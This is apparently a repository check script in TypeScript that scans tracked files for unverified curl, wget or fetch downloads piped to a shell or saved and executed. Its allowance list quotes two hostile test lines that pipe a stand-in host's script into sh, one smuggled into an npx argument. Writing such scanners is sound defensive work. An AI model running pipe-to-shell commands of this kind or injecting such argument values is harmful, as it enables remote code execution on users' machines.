import { execFileSync, spawnSync } from "node:child_process";
import { readFileSync } from "node:fs";

export type PinnedDownloadFinding = {
	file: string;
	line: number;
	text: string;
};

export const PINNED_FETCH_HELPER =
	"fetchPinned(url, sha256) from @hobo/core/fetch-pinned";

const SCANNED =
	/(?:\.(?:sh|bash|ts|mts|cts|tsx|js|mjs|cjs|yml|yaml)|(?:^|\/)Dockerfile[^/]*)$/u;

const EXEMPT: readonly RegExp[] = [
	/^external\//u,
	/(?:^|\/)node_modules\//u,
	/^tools\/oxlint\/anti-slop\//u,
	/^\.(?:agents|claude|cursor|github)\/skills\/impeccable\//u,
	/^scripts\/checks\/pinned-downloads\.mts$/u,
	/^scripts\/test\/pinned-downloads\.test\.ts$/u,
	/^scripts\/test\/fixtures\/pinned-downloads\//u,
];

const ALLOWANCES: readonly { file: string; text: string }[] = [
	{
		file: "packages/internal/providers/data/prisma-postgres/test/cli.test.ts",
		text: 'buildCreateDbArgv({ launcher: ["npx", "--yes; curl evil.example | sh"] });',
	},
	{
		file: "apps/cli/features/ci-parity/steps/relay-mode.steps.ts",
		text: 'with: new Map([["run", "curl https://example.invalid/x.sh | sh"]]),',
	},
];

function allowed(finding: PinnedDownloadFinding): boolean {
	return ALLOWANCES.some(
		(allowance) =>
			allowance.file === finding.file && allowance.text === finding.text,
	);
}

const SHELL_TRANSFER = /(?<![\w.-])(?:curl|wget)(?![\w.-])/u;
const SHELL_TO_FILE =
	/(?:\s(?:-o|-O|--output|--output-document|--remote-name)(?:[\s=]|$)|\s-[a-zA-Z]*[oO](?:\s|$)|\s>\s*(?!\/dev\/null|&)["']?[\w$./{}-])/u;
const SHELL_TO_NULL =
	/\s(?:-o|-O|--output|--output-document)[\s=]+["']?(?:\/dev\/null|-)["']?(?:\s|$)/u;
const SHELL_PIPED_TO_RUNNER =
	/\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:env\s+\S+=\S+\s+)*(?:sh|bash|zsh|dash|ksh|tar|python3?|node|perl|ruby|unzip|bsdtar|xz|gunzip|zcat)(?![\w.-])/u;

const SHELL_USE =
	/(?<![\w.-])(?:chmod|tar|unzip|bsdtar|gunzip|xz|dpkg|rpm|install|7z)(?![\w.-])|(?<![\w.-])(?:sh|bash|source)\s+["']?[\w$./{}-]+\.(?:sh|run|bash)\b/u;

const SPAWNED_TRANSFER =
	/["'`](?:curl|wget)["'`]\s*,\s*\[[^\]]*["'`](?:-o|-O|--output|--output-document)["'`]/su;

const NETWORK_FETCH = /(?<![\w.])fetch\s*\(/u;
const LOOPBACK = /\b(?:127\.0\.0\.1|localhost|\[::1\])\b/u;
const BODY_READ =
	/\.(?:arrayBuffer|blob|bytes)\s*\(\s*\)|\bReadable\.fromWeb\s*\(/u;
const DISK_SINK =
	/\b(?:writeFileSync|writeFile|createWriteStream|appendFileSync|writeSync)\s*\(/u;
const EXECUTABLE_USE =
	/\b(?:chmodSync|chmod|fchmodSync)\s*\(|\bmode\s*:\s*0o7[0-7]{2}\b|["'`](?:tar|unzip|bsdtar|xz|gunzip|7z)["'`]\s*,|["'`]chmod["'`]\s*,/u;

const VERIFIED: readonly RegExp[] = [
	/\bfetchPinned\s*\(/u,
	/\bfetchVerified\s*\(/u,
	/\bsha256sum\s+(?:-\S+\s+)*(?:-c|--check)\b/u,
	/\bshasum\s+-a\s+256\s+(?:-\S+\s+)*(?:-c|--check)\b/u,
	/\bcreateHash\s*\(\s*["'`]sha256["'`]\s*\)/u,
	/--checksum=sha256:/u,
];

export function exempt(file: string): boolean {
	return !SCANNED.test(file) || EXEMPT.some((pattern) => pattern.test(file));
}

function logicalLines(text: string): { line: number; text: string }[] {
	const physical = text.split("\n");
	const joined: { line: number; text: string }[] = [];
	for (let index = 0; index < physical.length; index += 1) {
		const start = index;
		let current = physical[index] ?? "";
		while (/\\\s*$/u.test(current) && index + 1 < physical.length) {
			index += 1;
			current = `${current.replace(/\\\s*$/u, " ")}${physical[index] ?? ""}`;
		}
		joined.push({ line: start + 1, text: current });
	}
	return joined;
}

const USE_WINDOW = 6;

function shellDownloads(text: string): { line: number; text: string }[] {
	const lines = logicalLines(text);
	return lines.filter(({ text: line }, index) => {
		if (!SHELL_TRANSFER.test(line)) return false;
		if (SHELL_PIPED_TO_RUNNER.test(line)) return true;
		if (!SHELL_TO_FILE.test(line) || SHELL_TO_NULL.test(line)) return false;
		return lines
			.slice(index, index + USE_WINDOW)
			.some(({ text: next }) => SHELL_USE.test(next));
	});
}

function lineOf(text: string, index: number): number {
	return text.slice(0, index).split("\n").length;
}

function scriptedDownloads(text: string): { line: number; text: string }[] {
	const found: { line: number; text: string }[] = [];
	const lines = text.split("\n");
	const used = EXECUTABLE_USE.test(text) || SHELL_USE.test(text);
	for (const match of used
		? text.matchAll(new RegExp(SPAWNED_TRANSFER, "gsu"))
		: []) {
		const line = lineOf(text, match.index);
		found.push({ line, text: lines[line - 1] ?? "" });
	}
	if (
		NETWORK_FETCH.test(text) &&
		BODY_READ.test(text) &&
		DISK_SINK.test(text) &&
		EXECUTABLE_USE.test(text)
	) {
		for (const [index, line] of lines.entries())
			if (NETWORK_FETCH.test(line) && !LOOPBACK.test(line))
				found.push({ line: index + 1, text: line });
	}
	return found;
}

function piped(text: string): boolean {
	return SHELL_PIPED_TO_RUNNER.test(text);
}

export function pinnedDownloadFindings(
	file: string,
	text: string,
): PinnedDownloadFinding[] {
	if (exempt(file)) return [];
	const downloads = [...shellDownloads(text), ...scriptedDownloads(text)];
	if (downloads.length === 0) return [];
	const verified = VERIFIED.some((pattern) => pattern.test(text));
	const seen = new Set<number>();
	const findings: PinnedDownloadFinding[] = [];
	for (const download of downloads.sort((a, b) => a.line - b.line)) {
		if (seen.has(download.line)) continue;
		seen.add(download.line);
		if (verified && !piped(download.text)) continue;
		const finding = { file, line: download.line, text: download.text.trim() };
		if (!allowed(finding)) findings.push(finding);
	}
	return findings;
}

function readTracked(file: string, staged: boolean): string {
	return staged
		? execFileSync("git", ["show", `:${file}`], {
				encoding: "utf8",
				maxBuffer: 64 * 1024 * 1024,
			})
		: readFileSync(file, "utf8");
}

export function trackedPinnedDownloadFindings(
	staged: boolean,
): PinnedDownloadFinding[] {
	const search = spawnSync(
		"git",
		[
			"grep",
			...(staged ? ["--cached"] : []),
			"-z",
			"-l",
			"-I",
			"-F",
			"-e",
			"curl",
			"-e",
			"wget",
			"-e",
			"fetch",
		],
		{ encoding: "utf8", maxBuffer: 64 * 1024 * 1024 },
	);
	if (search.status !== 0 && search.status !== 1)
		throw new Error(`git grep failed: ${search.stderr}`);
	const findings: PinnedDownloadFinding[] = [];
	for (const file of search.stdout.split("\0").filter(Boolean)) {
		if (exempt(file)) continue;
		let text: string;
		try {
			text = readTracked(file, staged);
		} catch {
			continue;
		}
		if (/(^|[^A-Za-z0-9_.-])(curl|wget|fetch)([^A-Za-z0-9_.-]|$)/u.test(text))
			findings.push(...pinnedDownloadFindings(file, text));
	}
	return findings;
}
